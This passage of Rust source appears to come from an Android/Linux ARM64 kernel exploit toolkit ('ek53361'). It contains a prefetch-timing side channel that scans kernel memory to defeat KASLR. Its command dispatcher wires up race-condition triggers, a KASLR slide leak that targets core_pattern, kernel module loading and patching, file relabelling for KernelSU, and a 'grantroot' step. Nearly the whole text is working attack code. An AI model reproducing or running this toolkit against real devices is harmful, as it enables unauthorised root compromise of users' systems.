            ffi::MAP_PRIVATE | ffi::MAP_ANONYMOUS,
            -1,
            0,
        ) as usize
    };
    let frq: u64;
    unsafe {
        std::arch::asm!("mrs {}, cntfrq_el0", out(reg) frq, options(nostack, nomem));
    }
    println!("[kaslrprobe] cntfrq_el0={frq}");
    // Amplified: 1000 prefetches per sample.
    fn amp(addr: usize, n: usize) -> (u64, u64) {
        fn cntvct() -> u64 {
            let x: u64;
            unsafe {
                std::arch::asm!("isb", "mrs {}, cntvct_el0", out(reg) x, options(nostack, nomem));
            }
            x
        }
        let mut min = u64::MAX;
        let mut sum = 0u64;
        for _ in 0..n {
            let t0 = cntvct();
            for _ in 0..1000 {
                unsafe {
                    std::arch::asm!("prfm pldl1keep, [{0}]", in(reg) addr, options(nostack, readonly));
                }
            }
            let t1 = cntvct();
            let d = t1.wrapping_sub(t0);
            if d < min {
                min = d;
            }
            sum = sum.wrapping_add(d);
        }
        (min, sum / n as u64)
    }
    let (ma_min, ma_avg) = amp(page, 50);
    let (ua_min, ua_avg) = amp(page + 0x1000_0000, 50);
    println!("[kaslrprobe] amp user mapped min={ma_min} avg={ma_avg} unmapped min={ua_min} avg={ua_avg}");
    let (mmin, mavg) = measure(page, 200);
    let (umin, uavg) = measure(page + 0x1000_0000, 200);
    println!("[kaslrprobe] user mapped min={mmin} avg={mavg}  unmapped min={umin} avg={uavg}");
    // Scan candidate kernel image range, 2MB steps.
    let start: usize = 0xffffffc000000000;
    let step: usize = 0x20_0000;
    let count: usize = 512; // 1 GiB
    let mut best: Vec<(u64, usize)> = Vec::new();
    for i in 0..count {
        let a = start + i * step;
        let (min, _avg) = measure(a, 20);
        best.push((min, a));
    }
    best.sort();
    println!("[kaslrprobe] fastest kernel candidates:");
    for (t, a) in best.iter().take(8) {
        println!("  {a:#x} min={t}");
    }
}

fn main() {
    let mut args: Vec<String> = env::args().skip(1).collect();
    if let Some(i) = args.iter().position(|a| a == "--profile") {
        if i + 1 < args.len() {
            let path = args[i + 1].clone();
            match profile::Profile::load(&path) {
                Ok(p) => {
                    println!("[profile] {path}");
                    profile::set(p);
                }
                Err(e) => eprintln!("[profile] {e}"),
            }
            args.drain(i..=i + 1);
        }
    }
    match args.first().map(|s| s.as_str()) {
        Some("extractko") => extractko::run(&args[1..]),
        Some("bindko") => bindko::run(&args[1..]),
        Some("mgrreg") => {
            mgrreg::run(&args[1..]);
        }
        Some("facts") => facts(),
        Some("race1") => run_race1(&args[1..]),
        Some("race2") => run_race2(&args[1..]),
        Some("faultprobe") => faultprobe(&args[1..]),
        Some("fseg") => fseg(&args[1..]),
        Some("skbprobe") => skbprobe(),
        Some("msgprobe") => msgprobe(),
        Some("keyprobe") => keyprobe(),
        Some("tracekm") => traceleak::self_test(&args[1..]),
        Some("credchild") => traceleak::cred_child(),
        Some("execprobe") => traceleak::exec_probe(),
        Some("loadko") => {
            let path = args.get(1).map(|s| s.as_str()).unwrap_or("");
            let params = args.get(2).map(|s| s.as_str()).unwrap_or("");
            if path.is_empty() {
                eprintln!("usage: ek53361 loadko <module.ko> [params]");
            } else {
                traceleak::load_ko(path, params);
            }
        }
        Some("grantroot") => traceleak::grant_root(),
        Some("patchko") => {
            kopatch::patchko(&args[1..]);
        }
        Some("relabel") => {
            let path = args.get(1).map(|s| s.as_str()).unwrap_or("");
            if path.is_empty() {
                eprintln!("usage: ek53361 relabel <path>");
            } else {
                traceleak::relabel_ksu_file(path);
            }
        }
        Some("tracetest") => traceleak::tracetest(),
        Some("safetest") => traceleak::safetest(),
        Some("nlprobe") => nlprobe(),
        Some("ipcprobe") => ipcprobe(),
        Some("kaslrprobe") => kaslrprobe(),
        Some("chain") => chain::chain(&args[1..]),
        Some("chain2") => chain::chain2(&args[1..]),
        Some("allocprobe") => chain::allocprobe(),
        Some("msprobe") => chain::msprobe(),
        Some("kaslrleak") => {
            match leak::kaslr_slide(profile::get().worker_cfi_link) {
                Ok((slide, uhid_base, worker)) => {
                    println!(
                        "[kaslrleak] worker=0x{worker:016x} uhid=0x{uhid_base:016x}"
                    );
                    println!("[kaslrleak] slide=0x{slide:x} OK (2MB aligned)");
                    println!(
                        "[kaslrleak] core_pattern.mode=0x{:x}",
                        0xffffffc082633decu64.wrapping_add(slide)
                    );
                }
                Err(e) => println!("[kaslrleak] failed: {e}"),
            }
        }
        Some("ringcal") => ring::ringcal(&args[1..]),
        Some("ringrace") => ring::ringrace(&args[1..]),
        Some("ringseg") => ring::ringseg(&args[1..]),
        Some("offrace") => official::offrace(&args[1..]),
        Some("offrace2") => official::offrace2(&args[1..]),
        _ => {
            eprintln!("usage: ek53361 facts | race1 [...] | race2 [...] | faultprobe [path] | fseg [...]");
            eprintln!("race1 requires {RUN_GATE}=1");
            eprintln!("race2 requires {RUN_GATE}=1 and EK53361_STAGE2=1 (holds a child on success)");
            std::process::exit(2);
        }
    }
}
